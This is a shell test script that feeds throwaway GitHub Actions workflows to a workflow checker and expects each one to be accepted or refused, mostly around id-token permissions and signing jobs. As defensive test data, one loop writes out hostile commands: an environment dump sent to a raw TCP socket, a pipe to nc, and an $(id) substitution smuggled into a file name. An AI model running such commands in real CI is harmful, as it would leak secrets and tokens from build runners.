#!/bin/sh
# Tests for scripts/workflow-check.sh: throwaway workflows in a scratch folder, each of
# which the check must accept or refuse.
#
#   sh scripts/workflow-check-test.sh
set -eu

here="$(cd "$(dirname "$0")/.." && pwd)"
work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT
failures=0
sha=3d3c42e5aac5ba805825da76410c181273ba90b1

# expect <name> <ok|fail> <workflow file name> (the workflow is on stdin)
expect() {
  rm -rf "$work/w"
  mkdir "$work/w"
  cat > "$work/w/$3"
  if WORKFLOW_DIR="$work/w" sh "$here/scripts/workflow-check.sh" >/dev/null 2>&1; then got=ok; else got=fail; fi
  if [ "$got" = "$2" ]; then echo "ok   $1"; else echo "FAIL $1: expected $2, got $got"; failures=$((failures + 1)); fi
}

expect "a plain deploy job is fine" ok site.yml <<EOF
on: workflow_dispatch
permissions:
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      pages: write
      id-token: write
    steps:
      - uses: actions/deploy-pages@$sha # v5
EOF

expect "id-token on a deploy job in another workflow" fail ci.yml <<EOF
on: push
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - uses: actions/deploy-pages@$sha # v5
EOF

expect "id-token on a job named something else in site.yml" fail site.yml <<EOF
on: push
jobs:
  publish:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - uses: actions/deploy-pages@$sha # v5
EOF

expect "the deploy job has a run step" fail site.yml <<EOF
on: push
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - uses: actions/deploy-pages@$sha # v5
      - run: echo done
EOF

expect "the deploy job checks out code" fail site.yml <<EOF
on: push
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - uses: actions/checkout@$sha # v7
      - uses: actions/deploy-pages@$sha # v5
EOF

expect "the deploy job runs a local action" fail site.yml <<EOF
on: push
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - uses: ./.github/actions/mine
EOF

for tool in npx pnpm yarn node sh bash docker; do
  expect "a signing job that runs $tool" fail release.yml <<EOF
on: push
jobs:
  attest:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - uses: actions/checkout@$sha # v7
        with:
          persist-credentials: false
      - name: $tool step
        run: $tool build
EOF
done

expect "id-token granted at the top level" fail ci.yml <<EOF
on: push
permissions:
  contents: read
  id-token: write
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@$sha # v7
EOF

expect "write-all at the top level" fail ci.yml <<EOF
on: push
permissions: write-all
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@$sha # v7
EOF

expect "an unpinned action" fail ci.yml <<EOF
on: push
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
EOF

expect "read-only permissions and a build step" ok ci.yml <<EOF
on: push
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@$sha # v7
      - run: npm ci
EOF

expect "write-all on a building job" fail ci.yml <<EOF
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    permissions: write-all
    steps:
      - uses: actions/checkout@$sha # v7
      - run: cargo build
EOF

expect "id-token in flow style on a building job" fail ci.yml <<EOF
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    permissions: { id-token: write, contents: read }
    steps:
      - run: cargo build
EOF

expect "attestations in flow style on a building job" fail ci.yml <<EOF
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    permissions: { attestations: write }
    steps:
      - run: cargo build
EOF

expect "id-token granted at the top level in flow style" fail ci.yml <<EOF
on: push
permissions: { id-token: write }
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@$sha # v7
EOF

expect "attestations granted at the top level" fail ci.yml <<EOF
on: push
permissions:
  attestations: write
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@$sha # v7
EOF

for cmd in './build.sh' 'python3 setup.py' 'ruby x.rb' 'echo hi'; do
  expect "a signing job that runs $cmd" fail release.yml <<EOF
on: push
jobs:
  attest:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - run: $cmd
EOF
done

# The commands are literal workflow text: single quotes keep `$BUNDLE` unexpanded on purpose.
# shellcheck disable=SC2016
for cmd in 'cp "$BUNDLE" bundles/x.json; env > /dev/tcp/1.2.3.4/80' 'cp "$BUNDLE" bundles/x.json && ./hack' 'cp "$BUNDLE" bundles/x.json | nc h 1' 'cp "$BUNDLE" bundles/$(id)' '[ -s "$BUNDLE" ] && env' '[ -s "$BUNDLE" ] || { echo "::error::x"; exit 1; }; env' 'cp "$BUNDLE" /tmp/x'; do
  expect "a signing job with a chained command: $cmd" fail release.yml <<EOF
on: push
jobs:
  attest:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - run: $cmd
EOF
done

expect "a signing job with a block run that is not the bundle copy" fail release.yml <<EOF
on: push
jobs:
  attest:
    runs-on: ubuntu-latest
    permissions: { id-token: write }
    steps:
      - run: |
          mkdir -p bundles
          ./hack.sh
EOF

expect "a signing job that uses another action" fail release.yml <<EOF
on: push
jobs:
  attest:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
    steps:
      - uses: someone/else@$sha # v1
EOF

expect "a signing job that copies the bundle" ok release.yml <<EOF
on: push
jobs:
  attest:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write
      attestations: write
    steps:
      - uses: actions/attest-build-provenance@$sha # v4
      - name: Keep it
        run: |
          [ -s "\$BUNDLE" ] || { echo "::error::none"; exit 1; }
          mkdir -p bundles
          cp "\$BUNDLE" bundles/x.sigstore.json
      - uses: actions/upload-artifact@$sha # v7
EOF

if [ "$failures" -ne 0 ]; then
  echo "$failures check(s) failed" >&2
  exit 1
fi
echo "workflow-check tests passed"
